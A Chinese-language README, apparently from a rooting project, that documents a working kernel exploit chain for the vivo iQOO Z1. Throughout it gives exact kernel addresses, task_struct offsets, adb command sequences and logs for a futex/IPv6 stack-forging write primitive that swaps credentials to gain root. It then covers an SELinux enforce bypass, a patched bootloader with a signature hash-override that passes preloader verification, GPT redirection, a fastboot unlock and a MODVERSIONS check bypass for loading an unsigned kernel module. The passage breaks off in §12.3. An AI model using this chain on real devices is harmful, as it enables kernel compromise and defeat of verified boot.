# iQOO Z1 (PD1986 · PD1986_A_8.21.29 · Android 12 / OriginOS Ocean) — 4.14 内核临时 root → 解锁 BL

记录 2026-12-29 在 iQOO Z1 上实际跑通的一整条路：

1. **临时 root**（§1–§8）：锁定 BL 下不刷分区、纯内核内存利用拿到 `uid=0` 属性命令通道；**重启即失效**，每次重启要重跑。
2. **用临时 root 解锁 BL**（§9–§11）：`em_enforce` 关 SELinux → 发现 UFS 写保护 → 打补丁 LK
   （`veify unlock` 验签恒通过 + cert2 hash-override 过 preloader 验签）→ 写到 `logdump` 区，
   「GPT 坍塌」重定向 `lk` 条目 → fastboot `veify unlock` → **BL 已解锁**
   （`ro.boot.flash.locked=0` / `ro.boot.verifiedbootstate=orange` / `ro.boot.vbmeta.device_state=unlocked`）。
3. **注意点**（含临时 root 漏到别人 task 的「漂移」情况）见 §10；解锁后的设备布局见 §11。
4. **已还原原厂 LK**（2026-12-30，§11.1）：把 GPT 的 `lk` 条目改回原区间即可（不写 LK），解锁状态在 seccfg，重启后仍是 orange/locked=0。
5. **Windows 11 上 UsbDk 可能出问题**：实测裸 fastboot 时 `UsbDk_StartRedirect` 会卡死不返回、把驱动状态弄坏
   （`sc stop UsbDk` 报 1052 停不掉，卡死的进程杀不掉，只能重启电脑）。**最好在 Linux 下用 libusb 直接跑**
   （PVE 主机 / Ubuntu 都行：`libusb-1.0.so.0` + ctypes/ pyusb，bulk OUT 0x01 / IN 0x81，几秒就完成）；Windows 上能用但别长时间折腾。

设备：vivo iQOO Z1（`PD1986` / V1986A，MT6889 / 天玑 1000+），Android 12 / OriginOS
Ocean（`PD1986_A_8.21.29`），内核 `4.14.186+`（`#1 SMP PREEMPT Wed Jan 28 2026`），
安全补丁 2024-02，BL 锁定（`ro.boot.flash.locked=1`、`ro.boot.vbmeta.device_state=locked`、
`ro.boot.verifiedbootstate=green`、`ro.boot.secureboot_enable=1`），SELinux enforcing。
`CONFIG_USER_NS=0`，所以不需要 user namespace 的通用链不可用。

---

## 1. 来源

从 **4.14-GhostLock-Root**（原仓在 vivo Y7s / MT6768 / 4.14.186 上实测）移植：
同一套 futex PI 重排队 + IPv6 `greqs` 栈上伪造 + `misc_list` 劫持原语，只把 Z1 的地址、
结构偏移和 `task_struct` 布局重新量了一遍，并修了原实现里导致随机崩溃的竞态（见 §4）。

原语一句话：`g4z1 --wptr X L` 在触发器成功时做 **`*(L) = X`**（同时附带 side-write
`*(X+8) = L`；如果分支走 child 路径则更麻烦，所以每次都用 `--keeper` 把进程赖住）。
`X = 0xffffff800a31cb40`（`boot_id` 的 ctl_table `.data` 槽）时，再读
`/proc/sys/kernel/random/boot_id` 可以把该槽指向的 16 字节当 payload 读回来（读原语）；
把 `L` 指向目标地址就是写原语。

---

## 2. Z1 实测常量（全部在本机真实验证）

内核 Image 的静态地址（运行时 = 静态 + KASLR slide）：

| 项目 | 值 |
|---|---|
| `KIMAGE_TEXT_BASE` | `0xffffff8008080000` |
| `init_task` | `0xffffff800a25bf40` |
| `init_task.tasks` | `+0x508`（上一节点在 `+0x510`） |
| `init_task.children` | `+0x628`（sibling 在 `+0x648`） |
| `misc_list` | `0xffffff800a31cd70`，`misc_mutex` = `0xa31cd40` |
| `boot_id` ctl_table `.data` 槽（读/写 gadget） | `0xffffff800a31cb40` |
| `init_cred` | `0xffffff800a26c428` |
| `__arch_copy_from_user` | `0xffffff800926fb40`（span 0x280） |
| `do_ipv6_setsockopt` | `0xffffff80091784fc`（span 0x13F8） |
| `SyS_setsockopt` | `0xffffff8009023b3c` |
| `sock_common_setsockopt` | `0xffffff800902f664` |
| `udpv6_setsockopt` | `0xffffff8009181258` |
| `ipv6_setsockopt` | `0xffffff8009178444` |
| `do_futex` / `sys_futex` | `0xffffff800818df10` / `0xffffff8008191fd8` |
| `__sched_setscheduler` | `0xffffff80080fd2b0` |
| `rt_mutex_adjust_prio_chain` | `0xffffff800813d7ac`（函数入口 0x813d700） |
| `misc_open` | `0xffffff80085dbfa0` |
| `selinux_state` / `selinux_init` | `0xffffff80098ace50` / `0xffffff8009974ef8` |

`task_struct`（Z1 被 randstruct 打乱，和 Y7s 不同！）：

| 字段 | 偏移 |
|---|---|
| `cred` | `0x638` |
| `real_cred` | `0x7f8` |
| `comm` | `0x7d8` |
| `alloc_lock` | `0x8b0` |
| `pi_lock` | `0x8b4` |
| `pi_waiters` | `0x8c0` |
| `pi_leftmost` | `0x8c8` |
| `pi_blocked_on` | `0x8d8` |
| `prio` | `0xbc` |
| `tasks` / `children` / `sibling` | `0x508` / `0x628` / `0x648` |
| `real_parent` / `group_leader` | `0x618` / `0x658` |

`cred` 对象 `uid` 在 `+0x04`，`euid` 在 `+0x14`（`gid` 等字段被重排，不要假设标准布局；
我们整个对象直接指向 pid1 的真实 cred，所以不需要知道其它字段位置）。

栈窗几何与 Y7s **完全一致**（`g3_layout_z1.h` 原样沿用）：

- `S_FRAME_SIZE = 0x140`，E = syscall 进入时栈顶（栈页+0x3EC0），W = E-0x270 = `W_INPAGE 0x3C50`
- waiter = E-0x1E0 = W+0x90（`G3_WAITER_OFF=0x90`）
- setsockopt 链：0x50+0x10+0x10+0x30+0x60+0x1a0，greqs 落在 do_ipv6 帧 +0x30
- `G3_DEV_MINOR=124`（`/dev/ion`，10,124），`G3_ION_PROBE_CMD=0xC0044901`

内核运行时段（KASLR）slide 从 `--wptr` 日志的 `wrote <runtime> -> <runtime>` 减静态地址得到，
例：`0xffffff87d345c450 - 0xffffff800a25c450 = 0x7c9000000`。

---

## 3. 一次成功拿到 root 的完整流程（实测输出）

> 以下 5 发（每发一个 `g4z1` 进程）必须在**同一个 boot** 内做完，中途不要重启。
> 每发都会留下一个 `--keeper` 驻留进程（栈上有悬挂 pi waiter，绝不能 kill）。

### 第 0 步：准备

```sh
adb push bin/g4z1 /data/local/tmp/g4z1
adb shell chmod 755 /data/local/tmp/g4z1
adb shell /data/local/tmp/g4z1 --selftest        # selftest: PASS
adb shell /data/local/tmp/g4z1 --probe-only       # perf KASLR + 栈基址探测 PASS
```

### 第 1 步：phase1 —— 泄漏 KASLR slide + 拿到一个 task_struct 地址

`--keeper --act --uid0 --fork-after 1500 --wptr 0xffffff800a25c450 0xffffff800a31cb40`：
`X = init_task+0x510`（`tasks.prev`），`L = boot_id 槽`。它会把 `tasks` 尾节点指针写进
`boot_id` 槽，随后读 `boot_id` 读出 16 字节 payload（其中 qword = 尾节点的地址）；
同时 `--act` 会创建一个叫 `y7sact` 的线程紧接着成为尾节点，让泄漏点指向我们自己的进程。

```sh
adb shell 'cd /data/local/tmp && rm -f p1.log && \
  setprop debug.z1f.cmd - && setprop debug.z1f.meta - && setprop debug.z1f.daemon - && \
  ( sleep 55 > /dev/null 2>&1 & ) && \
  setsid nohup ./g4z1 --keeper --uid0 --ns z1f --act --fork-after 1500 \
    --wptr 0xffffff800a25c450 0xffffff800a31cb40 --log /data/local/tmp/p1.log \
    > /dev/null 2>&1 < /dev/null &'
# 主机端什么都不做，sleep 65 秒（别让新进程把 tasks 尾巴挤掉）
adb shell 'tail -12 /data/local/tmp/p1.log'
```

实测日志（节选）：

```
[stamp] setsockopt rc=-1 errno=99 (expected -1/99)
[trigger] sched_setattr(tid=5507, NORMAL) rc=0 errno=0 (expect rc=0)
[wptr] trigger rc=0 errno=0; wrote 0xffffff87d345c450 -> 0xffffff87d351cb40 (alive => the erase took the !child branch)
[act] pthread_create rc=0 (the next leak must name this thread)
[gadget] payload=0xfffffff2584fd288  collateral(side-write value)=0xffffff87d351cb40
[target] tasks.tail node=0xfffffff2584fd288 -> task_struct=0xfffffff2584fcd80
```

从 `[wptr]` 行可得 slide（`0x7c9000000`）；从 `[gadget]` 行得 `task = node - 0x508 = 0xfffffff2584fcd80`
（pid 5506，keeper 主线程/act 线程）。

### 第 2 步：读 `init_task.children` → pid1 的 task

```sh
adb shell 'cd /data/local/tmp && setsid nohup ./g4z1 --keeper \
  --wptr 0xffffff800a25c568 0xffffff800a31cb40 --log /data/local/tmp/ch.log \
  > /dev/null 2>&1 < /dev/null & sleep 18; tail -4 /data/local/tmp/ch.log'
```

`0xffffff800a25c568 = init_task+0x628`。payload = pid1 的 sibling 节点：

```
[gadget] payload=0xfffffff436d18648  collateral(side-write value)=0xffffff87d351cb40
```

`pid1_task = 0xfffffff436d18648 - 0x648 = 0xfffffff436d18000`（两次实测都是页对齐结尾，正常）。
副作用只有 `*(init_task+0x628+8)=boot_id槽`，即 children.prev，无害。
（**不要**用 `init_task.tasks.next` 做读，side-write 会写坏 `tasks.prev`，约 20 秒后
`list_del corruption` 重启。）

### 第 3 步：读 pid1 的 cred 指针

```sh
adb shell 'cd /data/local/tmp && setsid nohup ./g4z1 --keeper \
  --wptr 0xfffffff436d18638 0xffffff800a31cb40 --rawx --log /data/local/tmp/f4.log \
  > /dev/null 2>&1 < /dev/null & sleep 18; tail -4 /data/local/tmp/f4.log'
```

`0xfffffff436d18638 = pid1_task + 0x638`（cred 字段）。payload = `cred`（也等于 `real_cred`）：

```
[gadget] payload=0xfffffff42588a9c0  collateral(side-write value)=0xffffff87d351cb40
```

### 第 4 步 / 第 5 步：把 keeper 的 cred 和 real_cred 指向 pid1 的 cred

```sh
# F5: cred  = pid1cred
adb shell 'cd /data/local/tmp && setsid nohup ./g4z1 --keeper \
  --wptr 0xfffffff42588a9c0 0xfffffff2584fd3b8 --raw --log /data/local/tmp/f5.log \
  > /dev/null 2>&1 < /dev/null & sleep 18; grep -E "^(Name|Uid)" /proc/5506/status; getprop debug.z1f.daemon'

# F6: real_cred = pid1cred（keeper_task + 0x7f8）
adb shell 'cd /data/local/tmp && setsid nohup ./g4z1 --keeper \
  --wptr 0xfffffff42588a9c0 0xfffffff2584fd578 --raw --log /data/local/tmp/f6.log \
  > /dev/null 2>&1 < /dev/null & sleep 18; grep -E "^(Name|Uid)" /proc/5506/status; getprop debug.z1f.daemon'
```

F5 之后立刻生效：keeper 主线程 `prctl(PR_SET_NAME,"i7rootd")` 把 comm 改成 `i7rootd`，
并在属性 `debug.z1f.daemon` 写 `i7rootd`（这一步是 keeper 里 `--act` 线程
`act_thread` 自己轮询 `getuid()==0` 后进入 `rootd_loop` 实现的）。实测：

```
Name:   i7rootd
Uid:    0   0   4294967282  0        # cred 已换；saved-set 字段是 randstruct 混出来的值
[prop]  debug.z1f.daemon = i7rootd
```

F6 之后 `real_cred` 也换掉，`/proc/5506/status` 的 `Uid:` 第一列变成 0。

---

## 4. 两个关键坑（为什么之前一直崩）

1. **timer tick IRQ 会冲掉伪造 waiter**（`_raw_spin_trylock+0x1c`，`rt_mutex_adjust_prio_chain+0x104`，
   `waiter->lock` 变成 `0x01000002` 的崩溃）。原版 main 用 `usleep(2000)` 等 victim 的
   `g_stamp_done`，victim 在用户态自旋这 2ms 里被时钟中断打断，中断从 EL0 走同一内核栈，
   把栈窗里的伪造 waiter 覆盖了。
   修复：main 改成纯自旋（`yield`，每 0x400 次才查一次 `mono_ms()` 超时），看到 stamp 后
   立刻 `sched_setattr` 触发，窗口从 2ms 缩到微秒级；并把 main 绑 CPU0、victim 绑 CPU1
   （`sched_setaffinity`）。改完 5 发一次都没崩。
2. **`--wptr X L` 的附带写入**：它除了 `*(L)=X` 还会写 `*(X+8)=L`。选 `X`/`L` 时要保证
   这个附带写入落在无关键位置（例如 `boot_id` 槽、`children.prev`）。

其它：

- 每次 `--wptr` 都要带 `--keeper`，因为这些进程的核栈上有悬挂的 pi waiter / 损坏的
  misc_list 节点，进程退出或新进程注册 misc 设备时可能 panic；
- `--wptr` 的 X/L 默认是静态地址（自动加 slide），`--rawx`/`--rawl`/`--raw` 关掉对应加 slide；
- 设备跑 10 分钟以上没问题（实测到 uptime 1000+s 才因为 `fscreate` 那次实验后重启过一次，
  与 root 本身无关；重启后需要从第 1 步重来）。

---

## 5. 属性通道（rootd）

keeper 主线程改名为 `i7rootd` 并进入 `rootd_loop`：轮询属性 `debug.z1f.cmd`，
执行结果写 `debug.z1f.meta`（`<rc> <总字节> <chunk数>`），数据按每 40 字节一条
十六进制写进 `debug.z1f.o000`、`o001`…

主机端小工具 `tools/rootd.py`（依赖 `adb` 在 PATH）：

```sh
python tools/rootd.py "id"
# uid=0 euid=0 gid=1481627000 pid=5506
python tools/rootd.py "ls /data/misc"          # shell 做不到的目录
python tools/rootd.py "cat /data/system/packages.list 0 200"
python tools/rootd.py "cat /proc/sys/kernel/kptr_restrict"
```

支持的命令：`id`、`cat <path> [off] [len]`、`ls <dir>`、`kill <pid>`、`chmod <path> <mode>`、
`copy <src> <dst>`（内核态整文件拷贝，可拷块设备）、`insmod <path>`、`rmmod <name>`、
`loopmount <img> <tgt> [fst]`、`mount`/`umount`、`writehex <path> <off> <nchunks>`、
`getx`/`setx`/`listx`、`fscreate <ctx>`/`fscreateread`、`dmesg <off> <len>`、`dmsgtail <n>`、
`klogsnap`/`klogslice`/`klogclear`/`klogdump`。

已实测：`CapEff/CapPrm = 0000003fffffffff`（全能力），SELinux 域 `u:r:init:s0`，Seccomp 0；
shell 被拒的路径（`/data/misc`、`/data/system/packages.list`）都能读。

---

## 6. 构建

```sh
# Android NDK r27c
$NDK/toolchains/llvm/prebuilt/windows-x86_64/bin/aarch64-linux-android24-clang.cmd \
    --target=aarch64-linux-android24 -O2 -o bin/g4z1 src/g4_write_z1.c
```

`src/target_z1.h` 里是 `task_struct`/`fops`/栈窗几何等结构常量（大量名字仍沿用 Y7s 的
`Y7S_` 前缀），`src/g3_layout_z1.h` 是 G3 存储器布局表，`src/g4_write_z1.c` 是主程序
（含 `--selftest`、`--probe-only`、`--wptr`、`--keeper`、`--uid0`、`--act`、rootd 等）。

---

## 7. 文件

```
README.md
bin/g4z1                 # 已编译（aarch64, NDK clang -O2）
src/g4_write_z1.c        # 主程序
src/g3_layout_z1.h       # G3 布局几何（与 Y7s 相同）
src/target_z1.h          # Z1 目标常量
tools/rootd.py           # 主机端属性通道 CLI
tools/z1calc.c           # mksh 做不了 64 位加减时用的小工具（add/sub）
tools/wh.py              # rootd writehex 小工具（em_enforce=0 等）
tools/z1_lk_build.py     # 生成补丁 LK 容器（verify 补丁 + cert2 hash-override）
tools/z1_gpt_redirect.py # GPT 重定向（lk 条目 → logdump）+ 重算主/备 CRC
tools/z1_unlock.py       # UsbDk 直连 fastboot：probe / unlock（veify unlock）
tools/pc_usbdk.py        # UsbDk ctypes 绑定（取自 v2339fa-unlock-and-root, MIT）
```

> ⚠️ **Windows 11 跑 UsbDk 的注意点（实测踩坑）**：`UsbDk_StartRedirect` 可能卡死不返回
> （本次在 Windows 11 上反复出现），之后所有 UsbDk 调用都返回拒绝访问，`sc stop UsbDk` 报 1052 停不掉，
> 卡在里面的 python 进程杀不掉（要等它自己退出），只能重启电脑。**推荐在 Linux 下直接 libusb 裸发**
> （`libusb-1.0.so.0`，bulk OUT 0x01 / IN 0x81，无 "host"+len 头），几行 ctypes 就够，稳定且快。

## 8. 已知限制（临时 root 部分）

- 临时 root，**重启失效**；每个 boot 要重跑一遍 5 步（约 2–3 分钟）。
- 只验证到 `uid=0` + 属性命令通道；KernelSU LKM 未移植验证。
- 5 个 keeper 进程驻留且不能杀；长时间跑不保证绝对稳定，建议拿到 root 后尽快做正事。
- `cred` 的 `gid` 等字段因 randstruct 不按标准偏移，别直接依赖 `/proc/status` 的 Gid 列。

---

## 9. 从临时 root 到解锁 BL（2026-12-29 实测）

### 9.0 结果

```
ro.boot.flash.locked        = 0
ro.boot.verifiedbootstate   = orange
ro.boot.vbmeta.device_state = unlocked
```

fastboot 里：`getvar:unlocked` no→yes，`secure` yes→no，`warranty` yes→no。
解锁后 LK 自己清 /data（首次启动要求清除数据/恢复出厂），解锁状态写进 seccfg/RPMB，重启保持。
重启后再验：`flash.locked=0`、`verifiedbootstate=orange`、`sys.boot_completed=1`。

完整链路：

```
临时 root（5 发 g4z1）→ rootd
   → 写 /sys/fs/selinux/em_enforce = 0（SELinux 变 Permissive）
   → 发现 UFS 写保护（lk/lk2/boot 写不进）
   → 打补丁 LK（thumb 补丁 + cert2 hash-override）并生成 64MB 镜像
   → 写到 logdump 区（不受写保护）
   → 改 GPT：lk 条目指向 logdump 范围（主+备，重算 CRC）
   → 重启（preloader 加载并验签通过补丁 LK）
   → adb reboot bootloader → UsbDk 直连 fastboot
   → download 0x280 零字节 + `veify unlock` → OKAY
   → getvar unlocked=yes → 正常重启 → 清数据 → 已解锁
```

### 9.1 关键发现 1：vivo 的 `em_enforce` 节点（SELinux 绕过）

- 向 `/sys/fs/selinux/enforce` 写 `0` 被拒（init 域没有 `SECURITY__SETENFORCE`）。
- 但 `selinuxfs` 下有一个 vivo/MTK 加的节点 **`/sys/fs/selinux/em_enforce`**，写 `0` 不需要该权限：
  ```
  rootd: writehex /sys/fs/selinux/em_enforce 0 1   # 写一字节 ASCII "0"
  ```
  之后 `enforce` 也读成 0、`getenforce` → `Permissive`。
- permissive 之后：`/sys/fs/selinux/policy` 可读（之前 13）；但 `/proc/kallsyms` 仍
  `kptr_restrict=2`；而且 **`/dev/block/sdc47`（lk）的 open 还是 EACCES 13** —— 说明那个
  EACCES 不是 SELinux，是厂商内核钩子。
- 每次重启恢复 Enforcing，需要重做。

### 9.2 关键发现 2：UFS 设备的写保护（SCSI DATA PROTECT）

- 写 `sdc48`（lk2）/整盘的 lk 区域：`write()` 先返回成功、**回读看到的只是 page cache**；
  `sync`/drop_caches 后是旧数据，dmesg：
  ```
  sd 0:0:0:2: [sdc] tag#0 Sense Key : 0x7 [current]
  sd 0:0:0:2: [sdc] tag#0 ASC=0x27 ASCQ=0x0
  print_req_error: critical target error, dev sdc, sector ...
  ```
  → **Sense Key 0x7 = DATA PROTECT，ASC 0x27 = Write Protected**，UFS 设备级拒绝。
- 范围：lk、lk2、boot 对应 LBA（实测 sdc47/sdc48/sdc49 区域都拒写）；misc 等其它分区可写
  （实测写 misc 尾部 4 字节、drop caches 后读回 OK）。
- **解锁后依然生效**（解锁后重启再试，lk 原分区依旧 `critical target error`，内容不变）。
- preloader 里有 `Clear UFS_LU_BOOT1/2/USER write protect` / RPMB `Secure Write Protect Conf Block`
  / `RPMB partition = %d, wp_type = %d, blknr, blkcnt` 字符串 → 写保护来自 RPMB 里的
  Secure Write Protect 配置，由 preloader 每 boot 设置/同步。
- 结论：酷安 V5「写 lk2 分区」的路子在本机走不通（lk2 也被写保护）→ 改成写**不受写保护的
  暂存分区**（`logdump`，正好 16384 个 4K 块 = 64MB = lk 同大），再改 GPT 把 `lk` 指过去。

### 9.3 LK 分析（Thumb-2，装载基址 0x4c400000）

- LK 容器（`lk`/`lk2` 分区镜像，64MB）：子镜像 `lk` 载荷 1298148B（容器 0x200..0x13d0e4）、
  cert1 @0x13d0f0（1697B）、cert2 @0x13d9a0（933B）、`lk_main_dtb` @0x13df50、它自己的 cert1/cert2。
  （VA = 0x4c400000 + 载荷内偏移）
- fastboot 的 `veify unlock` 命令 handler = `fb_do_verify` @ **0x4c4308a0**：
  - `strncmp(r0+1, "unlock", 6)==0` → `bl 0x4c4306bc`（authorization verify）→ 返回 r4
  - `clz / lsrs #5` 得 `(r4==0)?1:0` → 写 `g_verify_unlock_state`（静态 bss 0x4c545eea）
  - 成功（r4==0）→ `movs r0,#0; bl 0x4c46faf4`（seccfg 解锁函数，内部打印 "unlocked" /
    "seccfg not found"）→ 回 OKAY
  - 失败 → 打印 "verify fail"
- `0x4c4306bc` 的唯一调用点就是 `0x4c4308e8` → 把它入口改成 `movs r0,#0; bx lr`
  （`00 20 70 47`）即可让 `veify unlock` 恒通过。
  - 位置：载荷偏移 `0x306bc`（容器偏移 `0x308bc`），原字节 `2d e9 f0 4f`（`push.w {…,lr}`）。
  - 找调用点：Thumb-2 BL 编码扫描（目标 = `0x4c4306bc` 的只有这一处）。

### 9.4 cert2 hash-override（preloader 验签）

Z1 的 cert2 规则同 v2339fa（MT6989）：
- OID **2.16.886.2454.2.1** = `SHA-256(镜像数据，补 0 到 16 字节对齐)`；
- OID **2.16.886.2454.2.4** = `SHA-256(512 字节镜像头)`。

改完载荷后（工具 `tools/z1_lk_build.py`）：
1. `hh = sha256(512B 头)`、`ih = sha256(payload 补零到 16 对齐)`；
2. 在**未改动的已签名 cert2** 前面插入 90 字节 DER `[0]` 块（`a0 58 …`：OID 2.4 + BIT STRING(hh)，
   OID 2.1 + BIT STRING(ih)）→ 验签器按 OID 找哈希时取到第一个（这个块），签名仍对原 cert2；
3. cert2 头的 dsize `933 → 1023`，其后内容整体后移 80 字节（align16(1023)=1024、原 944），
   容器总长 64MB 不变（尾部截掉 80 字节）；
4. 容器里 `lk_main_dtb` 及其 cert1/cert2 平移后仍各自哈希一致（cert_fields 校验通过）。

实测：改 GPT 后 preloader 接受了这个容器并正常启动 → override 生效。

### 9.5 写入与 GPT 重定向（「GPT 坍塌」）

1. `adb push lk_patched.bin /data/local/tmp/`（64MB）。
2. 先按 §9.1 关 SELinux，再用 rootd `chmod /dev/block/sdc 0666`（之后 adb shell 的 dd 可直接用）。
3. 把补丁镜像写到 `logdump` 区（LBA 185506，offset 759,832,576）：
   ```sh
   adb shell 'dd if=/data/local/tmp/lk_patched.bin of=/dev/block/sdc bs=4096 seek=185506 conv=notrunc'
   ```
   logdump = 16384 个 4K 块 = 64MB，不受 UFS 写保护（实测无 critical target error）。
4. 改 GPT：entry 46（`lk`）的 first_lba/last_lba ← entry 17（`logdump`）的 `185506..201889`；
   重算 entries CRC32（写回 header +0x58）与 header CRC32（+0x10，算前先清零，覆盖头 92 字节）。
   主 GPT（LBA1 头 / LBA2 条目）和备份 GPT（LBA 31240191 头 / 31240184 条目）都要改。
   工具：`tools/z1_gpt_redirect.py`。
5. 写回（`dd bs=4096 seek=1/2/31240191/31240184 conv=notrunc`），sync + drop_caches 回读校验。
6. 重启 → preloader 读 GPT 的 `lk` → 从 logdump 读补丁 LK → 验签过 → 运行补丁 LK。

### 9.6 fastboot `veify unlock`

- `adb reboot bootloader` → UsbDk 看到 `0E8D:201C`（等 ~20s PnP 稳定）→ redirect（Windows 的 UsbDk 可能卡死，见 §7 的 ⚠️；Linux 下 libusb 直接开设备即可）
  → fastboot 接口 class `0xFF`/subclass `0x42`/protocol `0x03`，bulk OUT `0x01` / IN `0x81`，
  **裸帧**（无 "host"+len 头）。
- 探测：`getvar:unlocked`=no、`secure`=yes、`product`=k6889v1_64、`slot-count`=0、`serialno`=…
- `download:00000280` → `DATA` → 发 0x280 字节零 → `OKAY`
- `veify unlock` → **`OKAY`**
- `getvar:unlocked` → **yes**、`secure` → no、`warranty` → no
- 工具：`python tools/z1_unlock.py unlock`（`python tools/z1_unlock.py` 只读探测后 reboot）。

### 9.7 解锁之后

- `reboot` 回 Android：解除加密的 /data 因为解锁被清空，首次启动要求清除数据/恢复出厂，然后进系统。
- 恢复后：`ro.boot.flash.locked=0`、`ro.boot.verifiedbootstate=orange`、`vbmeta.device_state=unlocked`。
- 解锁状态在 seccfg/RPMB，重启保持。

---

## 10. 注意点 / 踩坑

### 10.1 临时 root 的「漂移」（leak 指到别人的 task）

- phase1 泄漏的是 `init_task.tasks` 链表**尾节点**的地址。开机初期系统还在不断 fork，
  尾节点很可能是别人的线程：实测抓到过 `Dns_100_*` 线程
  （payload → task_struct `0xfffffff5bdc53e00`，读 comm 得到 `Dns_100_`，不是 `y7s<pid>`）。
- 漂移时后续 F5/F6 会把 pid1 的 cred 指针写到那个线程上 → 不会出现 `i7rootd`
  （它的 act 线程轮询 `getuid()` 永远不到 0）；设备不崩（那个线程白得一个 root cred），重跑 phase1 即可。
- **判断方法**：phase1 后用 `--wptr <task+0x7d8> 0xffffff800a31cb40 --rawx` 读 comm，
  payload 必须等于日志里的 `y7s<pid>`；不对 = 漂移，等系统静下来（uptime 更久）重来。
- 第一次实测就是漂移：同一 boot 内改到 uptime ~8 分钟后重跑 phase1，读 comm 得到 `y7s5831` 才继续。
- **安静窗口**：phase1 的 setsp 采样要安静环境（设备上 `( sleep 55 >/dev/null 2>&1 & )`，主机
  `sleep 66` 期间不碰设备）。
- 另一次：phase1 正常之后发下一发时设备直接重启（原因未完全定位，可能和烧掉的窗口/残留 keeper 有关）。
  重启不丢解锁状态，重跑整条链即可。
- 每次调用都会留一个 resident keeper（不能 kill）；重跑会越积越多；重启清空。
- 读 comm 的副作用：`--wptr A slot --rawx` 还会把 slot 写进 `A+8`（comm 后半段），无害。

### 10.2 其它

- **page cache 欺骗**：dd 写块设备后，立即回读会看到「缓存里的新值」；要 `sync` + drop_caches
  后再读；写失败（UFS WP）看 dmesg 的 `critical target error`。
- `/dev/block/sdc47`（lk）open EACCES 与 SELinux 无关（permissive 后仍 13）；走 `/dev/block/sdc` 整盘偏移。
- 解锁后**不要 OTA / 不要线刷整机包 / 不要动 GPT / 不要回锁**：
  `lk` 条目现在指向 `logdump`，OTA/刷机会写这块区域或用原厂 LK 覆盖它。
- 解锁会清 /data：g4z1 等需要重推（本次实测 wipe 后 g4z1 不在了）。
- 每次重启 SELinux 回到 Enforcing，要重做 `em_enforce=0`。

---

## 11. 当前设备布局与待办

### 11.1 2026-12-30：已还原原厂 LK（标准 GPT，解锁保持）

解锁后停在「GPT 重定向 → logdump 里的补丁 LK」状态，后来用**只改 GPT、不写 LK** 的方式还原：

1. 读当前主/备 GPT（`/dev/block/sdc` 4K 扇区：主头 LBA1、主条目 LBA2..5；备条目 LBA31240184..187、备头 LBA31240191）。
2. entry 46（`lk`）的 first_lba/last_lba 改回原值 `353920..370303`；重算条目 CRC
   （`0x115a9c2c` → `0xb7563fbf`）与主/备头 CRC（offset 16 清零后对前 92 字节 crc32）。
3. `dd` 写回 4 个区域；回读 sha1 与重定向前的原件逐字节一致才重启（先备份到 PVE `/tmp/z1gpt/CUR_*`）。
4. `adb reboot` → 38 秒开机。

验证：`ro.boot.verifiedbootstate=orange`、`ro.boot.flash.locked=0`、`ro.boot.vbmeta.device_state=unlocked`，
Magisk `su -c id` → `uid=0(root) … u:r:magisk:s0`。

**为什么解锁能保持**：解锁状态在 **seccfg**（`/dev/block/sdc23`）偏移 `0xC`：解锁前 `01`(locked) → 解锁后 `03`(unlocked)；
`veify unlock` 的处理函数最终 `bl 0x4c46faf4`，其 r0=0 分支 `movs r0,#3` → 调 seccfg 写锁状态，和 LK 补丁无关。
LK 补丁只有 4 字节（`0x4c4306bc` → `movs r0,#0; bx lr`），只影响 fastboot 的 `veify unlock` 验签调用，不参与启动状态上报。
所以原厂 LK 读同一份 seccfg 照样 unlocked。

还原后的布局：entry 46 `lk` = 353920..370303（原厂 LK，从未被写过）；entry 17 `logdump` = 185506..201889。
遗留：logdump 区里仍有当时写入的 64MB 补丁 LK 容器（sha256 `443abd44416fb8fb61b1425290156703f448a75dcb8ee25d99641f5a36b28d18`），
无害、以后可被覆盖。紧急回退用的重定向 GPT 备份在 PVE `/tmp/z1gpt/CUR_*`（crc `0x115a9c2c`）。

### 11.2 待办（可选）

1. 解 UFS 写保护（纯研究；解锁与 root 都不依赖它）。
2. 后续持久 root 维护（Magisk 镜像刷写见 §12.5）。

---

## 12. UFS 安全写保护（SWP）配置块读取（2026-12-29 实测）

### 12.1 为什么之前读不到

- RPMB 的 SECURITY PROTOCOL(0xEC) 必须发给 **RPMB W-LU**（scsi `0:0:0:49476`，LUN 0xC4），
  发给 sdc 的 LUN 2 只会得到 `ILLEGAL REQUEST / INVALID FIELD IN CDB`。
- 内核没编 `CONFIG_CHR_DEV_SG` / `CONFIG_BLK_DEV_BSG`（无 /dev/sg*、无 bsg 类），用户态没有打到 W-LU 的路。
- `/dev/rpmb0`（MTK `drivers/char/rpmb`，Trustonic 路径 `CONFIG_TRUSTONIC_TEE_SUPPORT=y`）只开放
  READ_DATA / WRITE_DATA / PROGRAM_KEY，发不了 SEC_CONF_READ(0x0007)。

### 12.2 办法：手搓内核模块 `tools/z1swp.c`（+ `tools/z1swp_build.py`）

模块 init 里调：`rdev = ufs_mtk_rpmb_get_raw_dev()`；
`rpmb_cmd_seq(rdev, cmds, 2)`（裸帧接口，不做请求类型校验），
`cmds[0].flags=1`(OUT 请求帧) + `cmds[1].flags=0`(IN 响应帧)。

关键点（踩坑后确认）：

- **帧缓冲必须 kzalloc**（用 `rpmb_alloc_frames()`）：放模块 `.bss`（vmalloc）会在
  `ufshcd_queuecommand → scsi_dma_map → __swiotlb_map_sg_attrs` 里 cache 维护缺页 panic。
- **`block_count` 必须 = 0x0001**（BE），否则设备返回 `result=0x0001`(General failure)；
  请求帧 `req_resp=0x0007`(BE)、`data[0]=LUN`。响应 `req_resp` 是响应类型 `0x0700`，`result=0x0000` 为成功。
- MODVERSIONS 绕过：加一个假的 `__versions` 段（1 个 64B 假条目）→ `index.vers!=0`，
  4.14 的 `check_version` 找不到 `module_layout` 只 `pr_warn_once` 放行；
  不引用任何内核导出符号（函数地址从 `/proc/kallsyms` 取，`kptr_restrict` 可写 0，每次重启 KASLR 会变）。
- `struct module` 布局（4.14.186+，对 `do_init_module`/`SyS_delete_module`/`module_enable_ro`
  反汇编核对过）：`state=0x0,name=0x18,init=0x160,core_layout=0x180,init_layout=0x1d0,kallsyms=0x270,exit=0x310`，
  sizeof=0x340，`core_layout` 对齐 64；`vermagic=4.14.186+ SMP preempt mod_unload modversions aarch64`。
- arm64 `module_frob_arch_sections` 强制要求 `.plt` 和 `.init.plt` 两个段存在（可以为空）。
- init 返回 -5 让加载失败自动卸载（打印完就走，设备上不留模块）。

### 12.3 读出来的内容

响应 `data[256]`：`data[0]=LUN`，`data[1]=DATA LENGTH`（16=1 条, 32=2 条），条目从 `data[16]` 起，16 字节/条：
